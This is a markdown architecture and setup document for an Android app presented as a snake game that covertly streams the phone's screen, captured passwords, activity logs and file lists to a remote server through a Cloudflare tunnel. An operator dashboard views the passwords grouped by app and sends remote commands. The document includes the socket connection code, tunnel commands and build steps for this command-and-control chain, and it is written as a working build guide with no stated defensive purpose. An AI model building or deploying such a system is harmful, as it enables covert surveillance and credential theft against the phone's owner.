# 🏗️ System Architecture

## 📐 Complete Flow Diagram

```
┌─────────────────────────────────────────────────────────┐
│                    Phone APK (SnakeGame)                 │
│              React Native + Expo                          │
│  - Background service                                     │
│  - Screen capture                                        │
│  - Password monitoring                                    │
│  - Activity logging                                       │
└────────────────────┬────────────────────────────────────┘
                     │
                     │ Socket.IO Connection
                     │ (via Tunnel URL)
                     ▼
┌─────────────────────────────────────────────────────────┐
│              Cloudflare Tunnel                           │
│    https://abcd-1234.trycloudflare.com                   │
│    (Dynamic URL - changes on restart)                    │
└────────────────────┬────────────────────────────────────┘
                     │
                     │ Exposes & Routes
                     ▼
┌─────────────────────────────────────────────────────────┐
│              Server (localhost:3000)                     │
│         Node.js + Express + Socket.IO                    │
│  - Socket.IO server (real-time communication)            │
│  - API endpoints (/api/status, /api/devices)              │
│  - Device management                                     │
│  - Screen data handling                                  │
│  - Password data handling                                 │
│  - Activity log handling                                 │
└────────────────────┬────────────────────────────────────┘
                     │
                     │ Socket.IO Connection
                     │ (via Tunnel URL)
                     ▼
┌─────────────────────────────────────────────────────────┐
│              Dashboard (Cloudflare Pages)               │
│              React + Vite (Static)                       │
│  - Web interface                                         │
│  - Device selection                                      │
│  - Screen viewer                                         │
│  - Password viewer (app-wise grouped)                     │
│  - Activity log viewer                                   │
│  - File list viewer                                      │
└─────────────────────────────────────────────────────────┘
```

---

## 🔄 Data Flow

### 1. **Phone → Server**
```
Phone APK
  ↓ (Socket.IO)
Tunnel URL (https://abcd-1234.trycloudflare.com)
  ↓ (Routes to)
Server (localhost:3000)
  ↓ (Receives)
- Device registration
- Screen data
- Password data
- Activity logs
- File lists
```

### 2. **Server → Dashboard**
```
Server (localhost:3000)
  ↓ (Socket.IO broadcasts)
Tunnel URL (https://abcd-1234.trycloudflare.com)
  ↓ (Routes to)
Dashboard (Cloudflare Pages)
  ↓ (Displays)
- Connected devices
- Live screen
- Passwords (grouped by app)
- Activity logs
- File lists
```

### 3. **Dashboard → Phone (Commands)**
```
Dashboard (Cloudflare Pages)
  ↓ (User clicks)
- Start Screen Share
- Stop Screen Share
- Get Passwords
- Get Activity Log
- Get Files
  ↓ (Socket.IO command)
Tunnel URL (https://abcd-1234.trycloudflare.com)
  ↓ (Routes to)
Server (localhost:3000)
  ↓ (Forwards to)
Phone APK
  ↓ (Executes)
- Starts screen capture
- Stops screen capture
- Sends passwords
- Sends activity log
- Sends file list
```

---

## 🎯 Key Components

### **1. Phone APK (SnakeGame)**
- **Location:** `C:\apk\mobile`
- **Technology:** React Native + Expo
- **Connection:** Direct Socket.IO to tunnel URL
- **Features:**
  - Background service (always running)
  - Screen capture (every 1 second)
  - Password monitoring (auto-capture)
  - Activity logging
  - File access

### **2. Cloudflare Tunnel**
- **Purpose:** Exposes localhost:3000 to internet
- **URL Format:** `https://xxxx-xxxx-xxxx.trycloudflare.com`
- **Dynamic:** URL changes on restart
- **Free:** No cost, no account needed
- **Command:** `cloudflared tunnel --url http://localhost:3000`

### **3. Server (localhost:3000)**
- **Location:** `C:\apk\server`
- **Technology:** Node.js + Express + Socket.IO
- **Port:** 3000
- **Features:**
  - Socket.IO server (WebSocket + polling)
  - Device management
  - Data routing (phone ↔ dashboard)
  - API endpoints

### **4. Dashboard (Cloudflare Pages)**
- **Location:** `C:\apk\web`
- **Technology:** React + Vite
- **Hosting:** Cloudflare Pages (static)
- **Connection:** Socket.IO to tunnel URL
- **Features:**
  - Device selection
  - Live screen viewer
  - Password viewer (app-wise grouped)
  - Activity log viewer
  - File list viewer

---

## 🔗 Connection Details

### **Phone APK Connection**
```javascript
// mobile/services/SocketService.js
const DEFAULT_SERVER_URL = 'https://abcd-1234.trycloudflare.com';

socket = io(DEFAULT_SERVER_URL, {
  transports: ['websocket', 'polling'],
  timeout: 20000,
});
```

### **Dashboard Connection**
```javascript
// web/src/App.jsx
const SERVER_URL = 'https://abcd-1234.trycloudflare.com';

socket = io(SERVER_URL, {
  transports: ['websocket', 'polling'],
  timeout: 20000,
});
```

### **Server Setup**
```javascript
// server/server.js
const PORT = 3000;
server.listen(PORT, () => {
  console.log(`Server API: http://localhost:${PORT}/api`);
});
```

### **Tunnel Setup**
```bash
# server/
cloudflared tunnel --url http://localhost:3000
# Output: https://abcd-1234.trycloudflare.com
```

---

## 📊 Data Types

### **From Phone to Server:**
- `register` - Device registration
- `screen-data` - Screenshot + metadata
- `password-saved` - New password captured
- `password-list` - All passwords
- `activity-log` - Activity events
- `file-list` - File list

### **From Server to Dashboard:**
- `device-update` - Device list
- `screen-update` - New screenshot
- `new-password` - New password
- `password-list-update` - All passwords
- `new-activity` - Activity event
- `file-list-update` - File list

### **From Dashboard to Server:**
- `command` - User commands
  - `start_screen_capture`
  - `stop_screen_capture`
  - `get_passwords`
  - `get_activity_log`
  - `get_file_list`
  - `tap` / `swipe` (future)

### **From Server to Phone:**
- `command` - Commands to execute
  - `start_screen_capture`
  - `stop_screen_capture`
  - `get_passwords`
  - `get_activity_log`
  - `get_file_list`
  - `tap` / `swipe` (future)

---

## ✅ Benefits of This Architecture

1. **Server:** Runs locally - fast, easy, no hosting cost
2. **Tunnel:** Free Cloudflare Tunnel - exposes localhost to internet
3. **Dashboard:** Cloudflare Pages - always accessible, static hosting
4. **Phone:** Direct connection - low latency, real-time
5. **No Permanent Hosting:** Everything works with localhost + tunnel

---

## 🚀 Setup Flow

1. **Start Server:**
   ```powershell
   cd C:\apk\server
   npm start
   ```
   → Server runs on `localhost:3000`

2. **Start Tunnel:**
   ```powershell
   cd C:\apk\server
   .\cloudflared tunnel --url http://localhost:3000
   ```
   → Tunnel URL: `https://abcd-1234.trycloudflare.com`

3. **Set Tunnel URL:**
   - Update `mobile/services/SocketService.js`
   - Update `web/src/App.jsx`
   - Or use `GET_TUNNEL_URL.bat`

4. **Deploy Dashboard:**
   - Build: `cd web && npm run build`
   - Deploy to Cloudflare Pages
   - Dashboard connects to server via tunnel URL

5. **Install APK:**
   - APK has tunnel URL pre-configured
   - Installs → Auto-connects to server

---

## 🔄 Complete Data Flow Example

### **Scenario: User wants to see phone screen**

1. **Dashboard (Cloudflare Pages):**
   - User clicks "Start Screen Share"
   - Sends command via Socket.IO: `{ command: 'start_screen_capture' }`

2. **Tunnel:**
   - Routes command to server

3. **Server (localhost:3000):**
   - Receives command
   - Forwards to phone via Socket.IO

4. **Phone APK:**
   - Receives command
   - Starts screen capture
   - Captures screen every 1 second
   - Sends screenshots via Socket.IO: `{ image: base64, deviceId: 'xxx' }`

5. **Server:**
   - Receives screenshot
   - Broadcasts to dashboard: `{ deviceId: 'xxx', image: base64 }`

6. **Tunnel:**
   - Routes data to dashboard

7. **Dashboard:**
   - Receives screenshot
   - Displays on screen

---

**✅ Architecture Complete!** 🎉

